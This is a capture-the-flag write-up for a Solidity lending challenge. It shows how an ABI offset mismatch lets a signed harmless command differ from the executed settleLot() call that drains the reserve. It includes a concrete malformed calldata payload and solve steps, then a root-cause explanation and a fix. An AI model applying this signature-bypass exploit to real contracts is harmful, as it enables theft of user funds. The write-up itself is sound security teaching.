# Liquid Omens Analysis

## Summary

The challenge is solvable by abusing a mismatch between:

- `DirectivePreviewLib.load()`, which hashes the command bytes at a fixed location (`0x60`)
- `abi.decode(directive, (uint256, bytes))` in `LiquidationVenue.executeDirective()`, which uses the user-supplied dynamic offset at slot `0x20`

This lets the attacker produce one command for signature verification and a different command for actual execution.

The profitable payload is `settleLot()`, which transfers the entire remaining `stagedQuote` reserve to the player during liquidation.

## Relevant Code Path

### 1. Signed preview

`LiquidationEngine.liquidate()` computes:

- `preview = DirectivePreviewLib.load(directive)`
- `digest = DirectivePreviewLib.digest(preview, address(this))`
- `ecrecover(digest, signature) == keeperSigner`

The preview contains:

- `directiveKind`
- `keccak256(commandBytes)`

Relevant code:

```solidity
function liquidate(bytes calldata directive, bytes calldata signature) external returns (uint256 payout) {
    DirectivePreviewLib.DirectivePreview memory preview = DirectivePreviewLib.load(directive);
    bytes32 digest = DirectivePreviewLib.digest(preview, address(this));

    if (_recover(digest, signature) != keeperSigner) revert InvalidKeeperSignature();
    ...
    payout = venue.executeDirective(directive, borrower, player, seizedCollateral);
}
```

### 2. Preview parsing bug

In [`src/DirectivePreviewLib.sol`](/home/ryan/Downloads/ctf/liquid-omens-7064e987-d8d7-4dba-9ecf-cb1235dad6aa/src/DirectivePreviewLib.sol#L21), `load()` ignores the ABI offset word for the `bytes` field:

```solidity
assembly {
    let base := directive.offset

    mstore(preview, calldataload(base))
    commandDataOffset := add(base, COMMAND_DATA_OFFSET)   // fixed at 0x60
    commandLength := calldataload(add(base, COMMAND_LENGTH_OFFSET)) // fixed at 0x40
}
```

So the preview always hashes bytes from:

- length at `base + 0x40`
- data at `base + 0x60`

This is only correct if the ABI offset word is exactly `0x40`.

### 3. Actual execution

In [`src/LiquidationVenue.sol`](/home/ryan/Downloads/ctf/liquid-omens-7064e987-d8d7-4dba-9ecf-cb1235dad6aa/src/LiquidationVenue.sol#L42), the venue decodes the directive with normal ABI rules:

```solidity
(uint256 directiveKind, bytes memory command) = abi.decode(directive, (uint256, bytes));
```

That means the `bytes` payload is loaded from the attacker-controlled offset stored at slot `0x20`.

Result: the signed command and the executed command can differ.

## Exploit

Use a malformed ABI encoding:

- word `0x00`: `directiveKind = 1`
- word `0x20`: `offset = 0x80`
- word `0x40`: preview command length = `4`
- word `0x60`: preview command bytes = selector for `highlyProfitableTradingStrategy()` or `netInventory()`
- word `0x80`: actual command length = `4`
- word `0xa0`: actual command bytes = selector for `settleLot()`

`DirectivePreviewLib.load()` hashes the bytes at `0x60`, but `abi.decode()` executes the bytes at `0xa0`.

## Concrete Malformed Directive

Selectors:

- `highlyProfitableTradingStrategy()` -> `0xdaa98890`
- `settleLot()` -> `0x83b3094a`

One valid malformed directive is:

```text
0x
0000000000000000000000000000000000000000000000000000000000000001
0000000000000000000000000000000000000000000000000000000000000080
0000000000000000000000000000000000000000000000000000000000000004
daa9889000000000000000000000000000000000000000000000000000000000
0000000000000000000000000000000000000000000000000000000000000004
83b3094a00000000000000000000000000000000000000000000000000000000
```

Verification:

- preview hashes `0xdaa98890`
- actual decoded command is `0x83b3094a`

## Why `settleLot()` Wins

During `executeDirective()`:

- `activeBorrower`, `activeBeneficiary`, and `activeCollateral` are initialized first
- then the venue does `address(this).call(command)`

So `settleLot()` passes `onlySelf` and `NoActiveLot` checks.

Relevant code:

```solidity
function executeDirective(bytes calldata directive, address borrower, address beneficiary, uint256 collateralAmount)
    external
    returns (uint256 payout)
{
    ...
    (uint256 directiveKind, bytes memory command) = abi.decode(directive, (uint256, bytes));
    ...
    activeBorrower = borrower;
    activeBeneficiary = beneficiary;
    activeCollateral = collateralAmount;

    (bool success, bytes memory returndata) = address(this).call(command);
    ...
}

function settleLot() external onlySelf returns (uint256 payout) {
    if (activeBorrower == address(0)) revert NoActiveLot();

    uint256 seizedCollateral = activeCollateral;
    address beneficiary = activeBeneficiary;
    payout = stagedQuote;
    stagedQuote = 0;

    collateralToken.transfer(BURN_ADDRESS, seizedCollateral);
    quoteToken.transfer(beneficiary, payout);
}
```

`settleLot()` then:

- sets `payout = stagedQuote`
- zeroes `stagedQuote`
- transfers all quote tokens in the reserve to `activeBeneficiary` (the player)

Since `Challenge.isSolved()` only checks whether the player has at least `900 ether` of `oUSD`, draining the venue reserve solves the challenge as long as the reserve was seeded above the threshold.

## End-to-End Solve Strategy

1. Read `engine.keeperSigner()`.
2. If this is a standard `forge-ctf` deployment, match that address against keys derived from the default mnemonic used by [`CTFDeployer`](/home/ryan/Downloads/ctf/liquid-omens-7064e987-d8d7-4dba-9ecf-cb1235dad6aa/lib/forge-ctf/src/CTFDeployer.sol#L20).
3. Sign the digest for the preview command (`highlyProfitableTradingStrategy()` or `netInventory()`).
4. Submit the malformed directive above to `engine.liquidate(directive, signature)`.
5. The engine verifies the benign preview hash, but the venue executes `settleLot()` and transfers the full reserve to the player.

## Root Cause

The preview parser implements a hand-rolled ABI decoder that assumes the dynamic `bytes` field starts at `0x60`, while the real decoder honors the user-controlled offset. Signature verification is therefore performed over different bytes than execution.

## Fix

Decode the directive exactly once using canonical ABI decoding and compute the signed hash from the decoded command bytes:

```solidity
(uint256 directiveKind, bytes memory command) = abi.decode(directive, (uint256, bytes));
bytes32 digest = keccak256(
    abi.encode(
        PREVIEW_DOMAIN,
        block.chainid,
        engine,
        directiveKind,
        keccak256(command)
    )
);
```

Alternatively, reject any directive whose `bytes` offset is not exactly `0x40`, but canonical decoding is the safer fix.
